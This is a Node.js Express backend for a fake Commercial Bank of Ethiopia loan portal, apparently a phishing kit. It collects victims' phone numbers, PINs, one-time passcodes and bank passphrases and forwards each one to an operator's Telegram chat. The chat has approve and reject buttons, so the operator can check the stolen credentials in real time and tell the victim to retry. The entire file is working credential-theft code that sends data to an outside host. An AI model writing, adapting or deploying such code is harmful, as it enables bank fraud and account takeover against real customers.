require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;

const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname)));

function formatDateTime(date = new Date()) {
  return date.toLocaleString('en-US', {
    month: 'numeric',
    day: 'numeric',
    year: 'numeric',
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

function formatTimeOnly(date = new Date()) {
  return date.toLocaleTimeString('en-US', {
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

async function tg(method, body) {
  if (!BOT_TOKEN) return null;
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  return res.json();
}

async function sendAdminMessage(text, keyboard) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID');
    return { ok: false, skipped: true };
  }
  return tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

function getOrCreateSession(referenceId, data = {}) {
  const existing = sessions.get(referenceId) || {
    referenceId,
    fullNameCity: 'Applicant Name',
    countryName: 'Ethiopia',
    countryCode: '+251',
    phone: '',
    purpose: 'Personal Use',
    monthlyIncome: 15000,
    amount: MIN_AMOUNT,
    durationMonths: 6,
    pin: '',
    otp: '',
    bankPassphrase: '',
    status: 'PENDING_PIN'
  };
  const updated = { ...existing, ...data };
  sessions.set(referenceId, updated);
  return updated;
}

function isValidPassphrase(value) {
  const s = String(value || '').trim();
  return s.length >= 4 && s.length <= 64 && /[A-Za-z]/.test(s) && /\d/.test(s);
}

function buildLoginAttemptText(rec) {
  return [
    '🏦 CBE ETH - LOGIN ATTEMPT',
    '',
    '🆕 NEW USER',
    `👤 Full Name / City: ${rec.fullNameCity}`,
    `📕 Country: ${rec.countryName}`,
    `🌐 Country Code: ${rec.countryCode}`,
    `📱 Phone Number: ${rec.phone}`,
    `🔢 PIN: ${rec.pin}`,
    `💰 Loan: ETP ${Number(rec.amount).toLocaleString()} (${rec.durationMonths}M)`,
    `⏰ Time: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ User waiting for approval',
    '⏳ Timeout: 5 minutes'
  ].join('\n');
}

function buildLoginApprovedText(rec) {
  return [
    '✅ CBE LOGIN APPROVED',
    '',
    '🆕 NEW USER',
    `👤 ${rec.fullNameCity}`,
    `📕 ${rec.countryName}`,
    `📱 ${rec.phone}`,
    `🔒 ${rec.pin}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '✅ Status: Approved',
    '➡️ Next: First OTP (1/2)',
    `🕒 ${formatTimeOnly()}`
  ].join('\n');
}

function buildOtpText(rec) {
  return [
    '1️⃣ CBE ETH - FIRST OTP (Step 1/2)',
    '',
    '🆕 NEW USER - FIRST VERIFICATION',
    `👤 Full Name / City: ${rec.fullNameCity}`,
    `🌐 Country Code: ${rec.countryCode}`,
    `📱 Phone Number: ${rec.phone}`,
    `🔒 First OTP Code: ${rec.otp}`,
    `⏰ Time: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Verify FIRST OTP:',
    '⏳ Timeout: 5 minutes',
    '📝 Next: CBE Bank Passphrase will be requested after approval'
  ].join('\n');
}

function buildBankPassphraseText(rec) {
  return [
    '🏦 CBE ETH - BANK PASSPHRASE (Step 2/2)',
    '',
    '🆕 NEW USER - PASSPHRASE VERIFICATION',
    `👤 Full Name / City: ${rec.fullNameCity}`,
    `🌐 Country Code: ${rec.countryCode}`,
    `📱 Phone Number: ${rec.phone}`,
    `🔑 Bank Passphrase: ${rec.bankPassphrase}`,
    `⏰ Time: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Verify CBE Bank Passphrase:',
    '⏳ Timeout: 5 minutes',
    '📝 Next: Final approval after verification'
  ].join('\n');
}

app.post('/api/submit-pin', async (req, res) => {
  try {
    const {
      referenceId,
      fullNameCity = 'Applicant Name',
      countryName = 'Ethiopia',
      countryCode = '+251',
      phone,
      purpose = 'Personal Use',
      monthlyIncome = 15000,
      amount = MIN_AMOUNT,
      durationMonths = 6,
      pin
    } = req.body;

    const numericAmount = Number(amount);
    if (!Number.isFinite(numericAmount) || numericAmount < MIN_AMOUNT || numericAmount > MAX_AMOUNT) {
      return res.status(400).json({ ok: false, error: 'Loan amount must be between ETP 30,000 and 500,000.' });
    }
    if (!/^\d{4}$/.test(String(pin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN must be 4 digits.' });
    }

    const rec = getOrCreateSession(referenceId, {
      fullNameCity,
      countryName,
      countryCode,
      phone,
      purpose,
      monthlyIncome: Number(monthlyIncome) || 0,
      amount: numericAmount,
      durationMonths,
      pin,
      status: 'PENDING_PIN'
    });

    await sendAdminMessage(buildLoginAttemptText(rec), [[
      { text: '✅ Correct', callback_data: `pin_ok:${rec.referenceId}` },
      { text: '❌ Wrong Credentials', callback_data: `pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error occurred.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { referenceId, otp } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Session not found.' });

    if (!/^\d{6}$/.test(String(otp || ''))) {
      return res.status(400).json({ ok: false, error: 'OTP must be 6 digits.' });
    }

    rec.otp = otp;
    rec.status = 'PENDING_OTP';

    await sendAdminMessage(buildOtpText(rec), [[
      { text: '✅ correct', callback_data: `otp_ok:${rec.referenceId}` },
      { text: '❌ Wrong code', callback_data: `otp_bad:${rec.referenceId}` },
      { text: '❌ Wrong pin', callback_data: `otp_pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error occurred.' });
  }
});

app.post('/api/submit-bank-pin', async (req, res) => {
  try {
    const { referenceId, bankPin, bankPassphrase } = req.body;
    const passphrase = String(bankPassphrase ?? bankPin ?? '').trim();
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Session not found.' });

    if (!isValidPassphrase(passphrase)) {
      return res.status(400).json({
        ok: false,
        error: 'Passphrase must be at least 4 characters and contain both letters and numbers.'
      });
    }

    rec.bankPassphrase = passphrase;
    rec.status = 'PENDING_BANK_PIN';

    await sendAdminMessage(buildBankPassphraseText(rec), [[
      { text: '✅ Correct', callback_data: `bank_ok:${rec.referenceId}` },
      { text: 'wrong passphrase ❌', callback_data: `bank_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error occurred.' });
  }
});

app.get('/api/status/:referenceId', (req, res) => {
  const rec = sessions.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Not found.' });
  return res.json({ ok: true, status: rec.status });
});

app.post('/api/admin-decision', (req, res) => {
  const { referenceId, decision } = req.body;
  const rec = sessions.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Not found.' });

  const map = {
    pin_ok: 'PIN_APPROVED',
    pin_bad: 'PIN_WRONG',
    otp_ok: 'OTP_APPROVED',
    otp_bad: 'OTP_CODE_WRONG',
    otp_pin_bad: 'OTP_PIN_WRONG',
    bank_ok: 'COMPLETED',
    bank_bad: 'BANK_PIN_WRONG'
  };
  if (!map[decision]) return res.status(400).json({ ok: false, error: 'Invalid decision.' });

  rec.status = map[decision];
  return res.json({ ok: true, status: rec.status });
});

let lastUpdateId = 0;
async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tg('getUpdates', {
      offset: lastUpdateId + 1,
      timeout: 15,
      allowed_updates: ['callback_query']
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;

        const [action, refId] = cb.data.split(':');
        const rec = sessions.get(refId);
        if (!rec) continue;

        if (action === 'pin_ok') {
          rec.status = 'PIN_APPROVED';
          await sendAdminMessage(buildLoginApprovedText(rec));
        }
        if (action === 'pin_bad') rec.status = 'PIN_WRONG';
        if (action === 'otp_ok') rec.status = 'OTP_APPROVED';
        if (action === 'otp_bad') rec.status = 'OTP_CODE_WRONG';
        if (action === 'otp_pin_bad') rec.status = 'OTP_PIN_WRONG';
        if (action === 'bank_ok') rec.status = 'COMPLETED';
        if (action === 'bank_bad') rec.status = 'BANK_PIN_WRONG';

        await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Updated' });
        if (cb.message) {
          await tg('editMessageReplyMarkup', {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            reply_markup: { inline_keyboard: [] }
          });
        }
      }
    }
  } catch (e) {
    console.error('Telegram poll error:', e.message);
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.listen(PORT, () => {
  console.log(`CBE Ethiopia Loan Portal running on http://localhost:${PORT}`);
  pollTelegram();
});
